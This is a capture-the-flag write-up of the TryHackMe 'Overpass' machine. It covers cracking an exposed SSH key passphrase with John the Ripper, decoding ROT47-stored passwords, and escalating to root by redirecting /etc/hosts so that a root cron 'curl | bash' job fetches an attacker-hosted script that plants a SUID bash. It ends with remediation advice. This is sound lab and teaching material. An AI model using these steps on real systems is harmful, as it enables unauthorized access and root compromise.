# Overpass - TryHackMe Write-up

> **Platform:** TryHackMe  
> **Difficulty:** Easy  
> **Operating System:** Linux  
> **Author:** 0xl1w

---

# Executive Summary

This machine demonstrates how multiple seemingly minor weaknesses can be chained together to achieve full system compromise.

The attack started with web enumeration, where an exposed encrypted SSH private key was discovered inside the administrative panel. After recovering the passphrase, SSH access as **james** was obtained.

During local enumeration, the custom **Overpass Password Manager** and its source code revealed that credentials were protected only with the **ROT47** algorithm. Recovering the stored password provided additional insight into the application, although it was not sufficient for privilege escalation.

The final compromise resulted from an insecure cron job executed as **root**, which downloaded and executed a remote shell script without any integrity validation. By redirecting the trusted hostname to the attacker's machine, arbitrary code execution as **root** became possible.

---

# Attack Path

```
Reconnaissance
        │
        ▼
Web Enumeration
        │
        ▼
Admin Panel
        │
        ▼
Encrypted SSH Private Key
        │
        ▼
John the Ripper
        │
        ▼
SSH Access (james)
        │
        ▼
Password Manager Analysis
        │
        ▼
Source Code Review
        │
        ▼
ROT47 Credential Recovery
        │
        ▼
Local Enumeration
        │
        ▼
Cron Job Abuse
        │
        ▼
Remote Script Execution
        │
        ▼
Root
```

---

# Reconnaissance

As with every Linux target, I prefer performing two Nmap scans.

The first scan is a fast discovery scan used to identify live services.
![[1quicknmap.png]]

The second scan focuses on gathering additional information from the discovered ports.
![[1.1.png]]


After the scan completed, only two attack surfaces were available:

- HTTP
- SSH

Since web applications often expose useful information or credentials, I decided to begin with the HTTP service.

---

# Web Enumeration

The first step was manually inspecting the website.

I reviewed the page source looking for:

- hidden comments
- JavaScript files
- credentials
- development notes
- hidden endpoints

Nothing immediately useful appeared, therefore directory enumeration was the next logical step.
![[2web_recon.png]]

![[2.1web_recon.png]]


Directory brute forcing revealed several interesting locations.

```
/aboutus/
/css/
/downloads/
/img/
/admin/
```

The **/admin** endpoint immediately stood out because it was not linked from the main page.

---

# Administrative Panel

Opening the administration page revealed something far more valuable than expected.

Instead of a login form, an **encrypted RSA private SSH key** had been exposed.

![[3admin_panel.png]]


```text
-----BEGIN RSA PRIVATE KEY-----
Proc-Type: 4,ENCRYPTED
DEK-Info: AES-128-CBC,...
```

The important part was:

```text
Proc-Type: 4,ENCRYPTED
```

This confirms that the private key is protected with a **passphrase**, meaning it cannot be used directly for SSH authentication.

Fortunately, the page also contained an interesting note:

> "If you forget the password for this, crack it yourself."

This strongly suggested that recovering the passphrase was intended and likely feasible using a password cracking tool.

---

# Recovering the SSH Passphrase

The private key was saved locally.

```bash
nano id_rsa
```

The key was converted into a format supported by John the Ripper.

```bash
python3 /usr/share/john/ssh2john.py id_rsa > hash.txt
```

A dictionary attack using the **rockyou** wordlist successfully recovered the passphrase.

```bash
john hash.txt --wordlist=/usr/share/wordlists/rockyou.txt
john --show hash.txt
```

Recovered passphrase:

```
james13
```

---

# Initial Access

With both the encrypted private key and its recovered passphrase, SSH authentication became possible.

```bash
ssh -i id_rsa james@TARGET_IP
```

Successful login provided a shell as **james**.

![[4ssh_login.png]]

At this point the objective shifted from obtaining access to performing local enumeration in order to identify a privilege escalation path.

# Local Enumeration

After obtaining a shell as **james**, the next objective was identifying a viable privilege escalation path.

Rather than immediately searching for public exploits, I began with standard Linux enumeration.

The goal was to identify:

- Sensitive files
- Credentials
- Misconfigurations
- Scheduled tasks
- Privileged executables

---

# User Enumeration

Basic user information was collected.

```bash
id
whoami
hostname
pwd
```

Nothing unusual was immediately visible.

---

# Interesting Files

Listing the user's home directory revealed several interesting files.

```bash
ls -la
```

Among them, one file immediately attracted my attention.

```
todo.txt
```

---

# Investigating todo.txt

Reading the file revealed several development notes.

```bash
cat todo.txt
```

Output:

```
To Do:
> Update Overpass' Encryption, Muirland has been complaining that it's not strong enough
> Write down my password somewhere on a sticky note so that I don't forget it.
  Wait, we make a password manager. Why don't I just use that?
> Test Overpass for macOS, it builds fine but I'm not sure it actually works
> Ask Paradox how he got the automated build script working and where the builds go.
  They're not updating on the website
```

![[5todo.png]]

Several observations immediately stood out.

### Observation

The developer mentions:

- weak encryption
- a password manager
- an automated build script

These notes suggested that both the password manager and the build system deserved further investigation.

At this stage I decided to postpone researching the build process and focus on the password manager first.

---

# Searching for Overpass Artifacts

To locate anything related to Overpass, I searched the filesystem.

```bash
find / -iname "*overpass*" 2>/dev/null
```

Results:

```
/usr/bin/overpass
/home/james/.overpass
```

![[6overpass_c.png]]

Both findings appeared interesting.

The binary was likely the password manager itself, while the hidden file looked like its local database.

---

# Investigating .overpass

First, I identified the file type.

```bash
file ~/.overpass
```

Output:

```
ASCII text
```

Reading the file produced an unusual encoded string.

```bash
cat ~/.overpass
```

```
,LQ?2>6QiQ$JDE6>Q[QA2DDQiQD2J5C2H?=J:?8A:4EFC6QN.
```


At first glance, the contents did not resemble:

- Base64
- hexadecimal
- hashes
- common encodings

Since this appeared to be application-specific, the next logical step was investigating the password manager itself.

---

# Reverse Engineering the Password Manager

Instead of blindly guessing the encoding algorithm, I inspected the binary.

Running **strings** exposed several useful symbols.

```bash
strings /usr/bin/overpass
```

Interesting results included:

```
main.rot47
main.printAllPasswords
```


The presence of **main.rot47** strongly suggested that the application relied on the ROT47 algorithm for protecting stored credentials.

Rather than assuming this was correct, I decided to verify it by reviewing the application's source code.

---

# Reviewing the Source Code

Earlier web enumeration had revealed the following directory.

```
/downloads/src/
```

The source code could therefore be downloaded directly.

```bash
curl http://overpass.thm/downloads/src/overpass.go
```

After reviewing the source, the hypothesis was confirmed.

The application indeed implemented a custom **ROT47** function responsible for encoding and decoding stored passwords.

![[overpass.png]]

---

# Recovering Stored Credentials

Using the identified algorithm, the contents of `.overpass` were decoded.

Recovered credentials:

```json
[
    {
        "name":"System",
        "pass":"saydrawnlyingpicture"
    }
]
```


The recovered password matched the notes found inside `todo.txt`, confirming that the password manager simply stored credentials protected with ROT47 rather than proper encryption.

Although this password was interesting, it did not immediately provide privilege escalation.

Therefore, local enumeration continued.

---

# Standard Privilege Escalation Enumeration

The next step was checking the most common privilege escalation vectors.

## SUID Binaries

```bash
find / -perm -4000 -type f 2>/dev/null
```

Several SUID binaries were present.

```
sudo
pkexec
passwd
mount
fusermount
...
```


Although **pkexec** appeared interesting, its version alone was insufficient to conclude it was vulnerable, so this path was temporarily set aside.

---

## Linux Capabilities

Capabilities were enumerated.

```bash
getcap -r / 2>/dev/null
```

Only common networking capabilities were identified.

```
cap_net_raw
cap_net_bind_service
cap_net_admin
```

No immediately exploitable capability misconfiguration was discovered.

---

At this stage, traditional privilege escalation techniques had not produced a viable path.

The next logical step was investigating scheduled tasks and automated processes running as **root**.

# Cron Job Enumeration

Since the common privilege escalation techniques did not reveal a practical attack vector, I continued enumerating scheduled tasks.

System-wide cron jobs were inspected.

```bash
cat /etc/crontab
```

Among the default scheduled tasks, one custom entry immediately stood out.

```cron
* * * * * root curl overpass.thm/downloads/src/buildscript.sh | bash
```


---

# Analysis

This cron job executes every minute as **root**.

More importantly, it downloads a remote shell script and immediately pipes it into **bash**.

```text
root
 │
 ▼
curl overpass.thm/downloads/src/buildscript.sh
 │
 ▼
bash
```

Executing remotely downloaded code without any integrity verification is an extremely dangerous practice.

At this point the primary question became:

> **Can I influence what `overpass.thm` resolves to?**

If yes, arbitrary commands could potentially be executed as **root**.

---

# Verifying Name Resolution

To understand where **overpass.thm** pointed, I inspected the hosts file.

```bash
cat /etc/hosts
```

Output:

```text
127.0.0.1 localhost
127.0.1.1 overpass-prod
127.0.0.1 overpass.thm
```

![[etc.hosts.png]]

The hostname was statically resolved through `/etc/hosts`.

The next step was determining whether this file could be modified.

---

# Writable Hosts File

Unexpectedly, I was able to modify the hosts file.

This meant I could redirect the trusted hostname away from localhost and toward my attacking machine.

```
overpass.thm
        │
        ▼
127.0.0.1
        │
        ▼
ATTACKER_IP
```

After updating `/etc/hosts`, every request to **overpass.thm** would now reach my own HTTP server instead of the local web server.


---

# Hosting a Malicious Build Script

On the attacking machine, I recreated the directory structure expected by the cron job.

```text
/downloads/
└── src/
    └── buildscript.sh
```

A Python HTTP server was started.

```bash
python3 -m http.server 80
```


Initially, requests returned **404 Not Found**, indicating that the expected directory structure did not match the URL requested by cron.

After correcting the directory layout, requesting the script returned the expected contents.

```bash
curl http://overpass.thm/downloads/src/buildscript.sh
```

Output:

```bash
#!/bin/bash
id > /tmp/root.txt
```


This confirmed that the victim machine was now downloading **my** script instead of the original one.

---

# Verifying Remote Code Execution

To avoid attempting privilege escalation immediately, I first verified whether my script was actually being executed.

The script simply contained:

```bash
#!/bin/bash

id > /tmp/root.txt
```

After waiting for the next cron execution, the file appeared.

```bash
cat /tmp/root.txt
```

Output:

```text
uid=0(root) gid=0(root) groups=0(root)
```


This conclusively proved that arbitrary commands supplied through my web server were being executed by the cron job with **root privileges**.

At this stage, privilege escalation was fully confirmed.

---

# Obtaining a Root Shell

With confirmed root code execution, the payload was modified to create a SUID copy of Bash.

```bash
#!/bin/bash

cp /bin/bash /tmp/rootbash
chmod u+s /tmp/rootbash
```

After the cron job executed, the shell could be started with preserved privileges.

```bash
/ tmp/rootbash -p
```


![[root_shell_overpass.png]]

---

# Root Cause Analysis

The compromise was possible because a privileged scheduled task blindly trusted a remote resource.

Specifically:

- A cron job executed every minute as **root**.
- The script was downloaded over HTTP.
- No authentication or integrity verification was performed.
- The downloaded content was immediately executed using `bash`.
- The trusted hostname could be redirected by modifying local name resolution.

These individual weaknesses combined into a complete privilege escalation chain.

---

# Attack Chain

```text
User Shell (james)
        │
        ▼
Cron Enumeration
        │
        ▼
curl | bash executed as root
        │
        ▼
Writable /etc/hosts
        │
        ▼
Redirect overpass.thm
        │
        ▼
Host malicious buildscript.sh
        │
        ▼
Root executes attacker-controlled code
        │
        ▼
Privilege Escalation
```


# MITRE ATT&CK Mapping

| Technique | ID | Description |
|-----------|------|-------------|
| Active Scanning | T1595 | Enumerated exposed network services using Nmap. |
| Gather Victim Host Information | T1592 | Identified accessible directories and application components. |
| Valid Accounts | T1078 | Authenticated via SSH using recovered credentials. |
| Credentials from Password Stores | T1555 | Recovered credentials stored by the Overpass password manager. |
| Command and Scripting Interpreter | T1059.004 | Executed arbitrary Bash commands through the vulnerable cron job. |
| Scheduled Task / Cron | T1053.003 | Abused a cron job running as root. |
| Ingress Tool Transfer | T1105 | Delivered a malicious build script through an attacker-controlled web server. |
| Exploitation for Privilege Escalation | T1068 | Achieved root-level code execution by abusing an insecure privileged process. |

---

# Security Recommendations

The following security improvements would effectively mitigate this attack chain.

## 1. Never execute remote scripts directly

Avoid constructs such as:

```bash
curl URL | bash
```

Instead:

- download the script
- verify its integrity
- execute only trusted code

---

## 2. Validate downloaded files

Every downloaded build script should be authenticated using:

- SHA-256 verification
- Digital signatures
- GPG verification

---

## 3. Protect critical system files

Files such as:

```
/etc/hosts
```

must never be writable by unprivileged users.

---

## 4. Use HTTPS

The build server should communicate over HTTPS rather than HTTP to reduce the risk of traffic manipulation.

---

## 5. Apply the Principle of Least Privilege

The build process should not execute as **root** unless absolutely necessary.

A dedicated service account with minimal permissions would significantly reduce the impact of a compromise.

---

## 6. Protect Sensitive Material

The administrative interface should never expose:

- private SSH keys
- credentials
- configuration backups
- source code

---

## 7. Improve Credential Storage

ROT47 is **not encryption**.

Passwords should be protected using modern cryptographic techniques instead of reversible encoding algorithms.

---

# Lessons Learned

This machine reinforced several important penetration testing concepts.

## Technical Lessons

- Never overlook development notes such as `todo.txt`.
- Custom applications often reveal valuable information through source code analysis.
- Weak encoding algorithms should never be assumed to provide security.
- Enumerating scheduled tasks is just as important as checking SUID binaries.
- `curl | bash` running with elevated privileges should immediately be considered a high-risk finding.

---

## Personal Lessons

During this assessment I noticed that I initially focused on common privilege escalation techniques such as:

- SUID binaries
- pkexec
- Linux Capabilities

Although this is a valid enumeration strategy, none of these paths proved useful.

The real breakthrough came from carefully reading `todo.txt`, understanding the application's build process, and investigating automated tasks executed by the system.

This machine reinforced an important lesson:

> Privilege escalation is often achieved by understanding how the system operates rather than searching for public exploits.

---

# Commands Reference

## Reconnaissance

```bash
nmap -sSCV -p22,80 TARGET_IP
```

---

## Directory Enumeration

```bash
gobuster dir
dirsearch
ffuf
```

---

## SSH Key Recovery

```bash
python3 ssh2john.py id_rsa > hash.txt

john hash.txt --wordlist=rockyou.txt

john --show hash.txt
```

---

## Initial Access

```bash
ssh -i id_rsa james@TARGET_IP
```

---

## Local Enumeration

```bash
id

hostname

find / -perm -4000 -type f 2>/dev/null

getcap -r / 2>/dev/null

cat /etc/crontab

find / -iname "*overpass*" 2>/dev/null

strings /usr/bin/overpass

cat ~/.overpass
```

---

## Source Code Review

```bash
curl http://overpass.thm/downloads/src/overpass.go
```

---

## Privilege Escalation

```bash
cat /etc/hosts

python3 -m http.server 80

curl overpass.thm/downloads/src/buildscript.sh

cat /tmp/root.txt
```

---

# Conclusion

This machine demonstrates how several low-severity issues can be chained into a complete system compromise.

The attack began with an exposed encrypted SSH private key, followed by source code analysis of the custom password manager. Reviewing the application's implementation revealed the use of ROT47, allowing stored credentials to be recovered.

Privilege escalation became possible because a privileged cron job continuously downloaded and executed a remote script without verifying its authenticity. By redirecting the trusted hostname to an attacker-controlled server, arbitrary code execution as **root** was achieved.

Although the machine is rated **Easy**, it effectively demonstrates the importance of careful enumeration, source code review, and understanding how automated system processes interact with trusted resources.

---
# References

- TryHackMe — Overpass
- John the Ripper
- MITRE ATT&CK Framework
- GTFOBins
- Linux Privilege Escalation